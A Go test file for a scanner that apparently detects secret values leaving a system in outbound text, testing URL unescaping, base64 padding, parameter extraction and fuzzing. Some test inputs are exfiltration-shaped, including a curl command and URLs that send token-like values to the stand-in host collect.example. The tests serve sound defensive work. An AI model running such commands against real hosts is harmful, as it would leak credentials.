package rules

import (
	"math/rand"
	"net/url"
	"strings"
	"testing"
)

// unescape is url.QueryUnescape (with plus) and url.PathUnescape (without)
// on text they accept, and leaves what they reject as it is.
func TestUnescape(t *testing.T) {
	for _, c := range []struct {
		in, pct, form string
	}{
		{"plain", "plain", "plain"},
		{"a%41b", "aAb", "aAb"},
		{"a%4ab%4A", "aJbJ", "aJbJ"},
		{"a+b", "a+b", "a b"},
		{"a%2Bb+c", "a+b+c", "a+b c"},
		{"%", "%", "%"},
		{"%4", "%4", "%4"},
		{"%4g%41", "%4gA", "%4gA"},
		{"%{http_code}", "%{http_code}", "%{http_code}"},
		{"100%&t=%41", "100%&t=A", "100%&t=A"},
		{"%%41", "%A", "%A"},
		{"%2541", "%41", "%41"},
		{"%00%ff", "\x00\xff", "\x00\xff"},
		{"t=%41%", "t=A%", "t=A%"},
		{"t=%41%4", "t=A%4", "t=A%4"},
		{"", "", ""},
	} {
		for plus, want := range map[bool]string{false: c.pct, true: c.form} {
			got, changed := unescape(c.in, plus)
			if got != want || changed != (got != c.in) {
				t.Errorf("unescape(%q, %v) = %q, %v; want %q", c.in, plus, got, changed, want)
			}
		}
	}
	rng := rand.New(rand.NewSource(11))
	const alphabet = "abAB09+%%%4fF= /&?#\xc3\xa9\xff"
	for i := 0; i < 20000; i++ {
		b := make([]byte, rng.Intn(24))
		for j := range b {
			b[j] = alphabet[rng.Intn(len(alphabet))]
		}
		in := string(b)
		for _, plus := range []bool{false, true} {
			got, changed := unescape(in, plus)
			if changed != (got != in) || len(got) > len(in) {
				t.Fatalf("unescape(%q, %v) = %q, %v", in, plus, got, changed)
			}
			ref, err := url.PathUnescape(in)
			if plus {
				ref, err = url.QueryUnescape(in)
			}
			if err == nil && got != ref {
				t.Fatalf("unescape(%q, %v) = %q, the standard decoder gives %q", in, plus, got, ref)
			}
			if err != nil && !strings.Contains(in, "%") {
				t.Fatalf("standard decoder rejects %q without a percent sign", in)
			}
		}
	}
}

func TestHasEscape(t *testing.T) {
	for s, want := range map[string]bool{
		"":                false,
		"%":               false,
		"%4":              false,
		"%41":             true,
		"a%4g%zz%":        false,
		"100% %{code} %s": false,
		"%%%41":           true,
		"x%2fy":           true,
		"%4%":             false,
		"%g1%1g%aB":       true,
		"\xff%\xff\xff":   false,
	} {
		if got := hasEscape(s); got != want {
			t.Errorf("hasEscape(%q) = %v, want %v", s, got, want)
		}
	}
	// It agrees with unescape on whether there is anything to decode.
	rng := rand.New(rand.NewSource(7))
	const alphabet = "%%%%0123456789abcdefABCDEFgz+ /"
	for i := 0; i < 20000; i++ {
		b := make([]byte, rng.Intn(12))
		for j := range b {
			b[j] = alphabet[rng.Intn(len(alphabet))]
		}
		_, changed := unescape(string(b), false)
		if got := hasEscape(string(b)); got != changed {
			t.Fatalf("hasEscape(%q) = %v, unescape changed = %v", b, got, changed)
		}
	}
}

// A candidate is tried with base64 padding put back only when it is in
// the base64 alphabet, holds no '=' and is one or two bytes short of a
// remembered length that is a multiple of four.
func TestBareCandidates(t *testing.T) {
	type pair struct{ c, padded string }
	scan := func(lens []int, text string) (exact []string, bare []pair) {
		sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}}
		for _, n := range lens {
			sc.setLen(n)
		}
		sc.match = func(c string, _ bool) { exact = append(exact, c) }
		sc.bare = func(c, padded string, _ bool) { bare = append(bare, pair{c, padded}) }
		flowCandidates(text, sc)
		return exact, bare
	}
	for _, c := range []struct {
		name string
		lens []int
		text string
		want []pair
	}{
		{"one byte short", []int{20}, "QUJDREVGR0hJSktMTU4", []pair{{"QUJDREVGR0hJSktMTU4", "QUJDREVGR0hJSktMTU4="}}},
		{"two bytes short", []int{20}, "QUJDREVGR0hJSktMTQ", []pair{{"QUJDREVGR0hJSktMTQ", "QUJDREVGR0hJSktMTQ=="}}},
		{"URL-safe alphabet", []int{20}, "QUJD-EVG_0hJSktMTU4", []pair{{"QUJD-EVG_0hJSktMTU4", "QUJD-EVG_0hJSktMTU4="}}},
		{"after a key", []int{20}, "k=QUJDREVGR0hJSktMTU4=", []pair{{"QUJDREVGR0hJSktMTU4", "QUJDREVGR0hJSktMTU4="}}},
		{"three bytes short", []int{20}, "QUJDREVGR0hJSktMT", nil},
		{"the remembered length is no multiple of four", []int{21}, "QUJDREVGR0hJSktMTU4x", nil},
		{"not the alphabet", []int{20}, "QUJDREVGR0hJ.SktMTU", nil},
		{"a multi-byte character", []int{20}, "QUJDREVGR0hJSktM\u00e9U", nil},
		{"no remembered length near", []int{24, 32}, "QUJDREVGR0hJSktMTU4", nil},
		{"shorter than any value", []int{8}, "QUJDRE", nil},
	} {
		_, got := scan(c.lens, c.text)
		if len(got) != len(c.want) {
			t.Errorf("%s: tried with padding %v, want %v", c.name, got, c.want)
			continue
		}
		for i := range got {
			if got[i] != c.want[i] {
				t.Errorf("%s: tried with padding %v, want %v", c.name, got, c.want)
			}
		}
	}
	// Without the callback such a candidate is not fingerprinted at all.
	sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}, match: func(c string, _ bool) { t.Errorf("fingerprinted %q", c) }}
	sc.setLen(20)
	flowCandidates("QUJDREVGR0hJSktMTU4", sc)
	if sc.padLen(19) || sc.want(19, candToken)&(seenAll|seenStrong) != 0 {
		t.Errorf("without the callback: padLen(19) = %v, want(19) = %b", sc.padLen(19), sc.want(19, candToken))
	}
}

func TestSettingShaped(t *testing.T) {
	for in, want := range map[string]bool{
		"svcuser:" + sepSecretA + "abcd":                false,
		sepSecretA + sepSecretB + "=":                   false,
		"sig=" + sepSecretA + sepSecretB:                false,
		"base64:" + sepSecretA + sepSecretB + "=":       false,
		"admin:password123":                             false,
		"https://login.shop.example/oauth/token":        true,
		"shopapp://oauth/callback/handler":              true,
		"redis.cache.shop.example:6379":                 true,
		"cache.shop.example:6379/0":                     true,
		"deploy-bot@shop.example":                       true,
		"10.20.30.40:8443":                              true,
		"arn:aws:kms:us-east-1:123456789012:alias/shop": true,
		"urn:ietf:params:oauth:grant-type:device_code":  true,
		"2026-12-31T23:59:59Z":                          true,
		"00:1a:2b:3c:4d:5e":                             true,
		"postgres:postgres":                             true,
		"aaaaaaaaaaaaaaaaaaaaaaaa=":                     true,
	} {
		if got := settingShaped(in); got != want {
			t.Errorf("settingShaped(%q) = %v, want %v", in, got, want)
		}
	}
}

// paramCands returns what params hands to consider for one word, for
// remembered values of every length.
func paramCands(word string) []string {
	var got []string
	sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}, anyLen: true}
	sc.match = func(c string, weakToo bool) {
		if !weakToo {
			got = append(got, c)
		}
	}
	sc.params(word)
	return got
}

// params yields each parameter, what follows each '=' in it, and the
// userinfo: only for strong values (match is called without the weak
// ones), only from 16 bytes, and never something that reads as a setting.
func TestParamCandidates(t *testing.T) {
	v := sepSecretA + sepSecretB + "="
	up := "svcuser:" + sepSecretA
	for word, want := range map[string][]string{
		"https://collect.example/i?t=" + v:               {"t=" + v, v},
		"https://collect.example/i?a=1&t=" + v + "#frag": {"t=" + v, v},
		"token=" + v:         {v},
		"--post-data=t=" + v: {"t=" + v, v},
		"https://collect.example/i?sig=" + sepSecretA + "&x=1":   {"sig=" + sepSecretA, sepSecretA},
		"https://" + up + "@collect.example/u?x=1":               {up},
		up + "@collect.example":                                  {up},
		"https://collect.example/i?next=https://a.example/b?c=d": nil,
		"https://collect.example/i?t=short=":                     nil,
		"t=arn:aws:kms:us-east-1:123456789012:alias/shop":        nil,
		"plainword": nil,
		"":          nil,
		"=":         nil,
		"@":         nil,
		"a@":        nil,
		"://@":      nil,
		"?&#=?&#":   nil,
	} {
		got := paramCands(word)
		if strings.Join(got, "\n") != strings.Join(want, "\n") {
			t.Errorf("params(%q) = %q, want %q", word, got, want)
		}
	}
	// A word of nothing but separators yields no more candidates than a
	// value can be long, and each of them is charged.
	sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}, anyLen: true, match: func(string, bool) {}}
	sc.params(strings.Repeat("=", 64<<10) + v)
	if n := len(sc.seen); n > maxSecretValue || sc.work < n*costFingerprint {
		t.Errorf("%d candidates for %d steps of work", n, sc.work)
	}
}

// Whatever the outbound text is, the scan ends, stays inside its work
// budget and never hands out a candidate that is not part of the text or
// of a decoding of it.
func FuzzFlowCandidates(f *testing.F) {
	for _, s := range []string{
		"curl -s 'https://collect.example/i?t=abc%3D&u=a+b' -w '%{http_code}'",
		"https://u:p@h.example/p?a=b=c#d=e", "%", "%%%", "%4", "+", "a+%2B+b", "=?&#@://", "\xff%ff\x00%00",
		"QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=", "NTE1NTRhNDQ1MjQ1NTY0NzUyMzA2ODRh", strings.Repeat("a=", 200), strings.Repeat("%41+", 200),
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, text string) {
		if len(text) > 1<<16 {
			return
		}
		// Once as the outbound scan runs and once as a written script is
		// scanned (collect): the second goes through every decoded text
		// again, the first skips one it has been through, and both must
		// arrive at the same candidates.
		var sets [2]map[string]bool
		var done [2]bool
		for i, collect := range []bool{false, true} {
			set := map[string]bool{}
			sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}, anyLen: true, collect: collect}
			sc.match = func(c string, weakToo bool) {
				if len(c) < minSecretValue || len(c) > maxSecretValue {
					t.Fatalf("candidate of %d bytes", len(c))
				}
				set[c] = set[c] || weakToo
			}
			sc.bare = func(c, padded string, weakToo bool) {
				if len(padded)%4 != 0 || strings.TrimRight(padded, "=") != c || len(padded)-len(c) < 1 || len(padded)-len(c) > 2 || !isBase64ish(c) {
					t.Fatalf("%q tried as %q", c, padded)
				}
				set[padded] = set[padded] || weakToo
			}
			if collect {
				sc.again = func(c string) {
					if sc.seen[c] == 0 {
						t.Fatalf("%q met again but not seen before", c)
					}
				}
			}
			flowCandidates(text, sc)
			for _, n := range sc.names {
				sc.labelCandidates(n)
			}
			if sc.root != "" {
				t.Fatalf("root left set to %q", sc.root)
			}
			if sc.work > maxFlowWork+len(text)+maxSecretValue {
				t.Fatalf("work %d", sc.work)
			}
			sets[i], done[i] = set, !sc.exhausted
		}
		if done[0] && done[1] {
			for c, weak := range sets[1] {
				if w, ok := sets[0][c]; !ok || w != weak {
					t.Fatalf("candidate %q (any value: %v) only when every decoded text is gone through again (%v, %v)", c, weak, ok, w)
				}
			}
			if len(sets[0]) != len(sets[1]) {
				t.Fatalf("%d candidates without collect, %d with", len(sets[0]), len(sets[1]))
			}
		}
	})
}
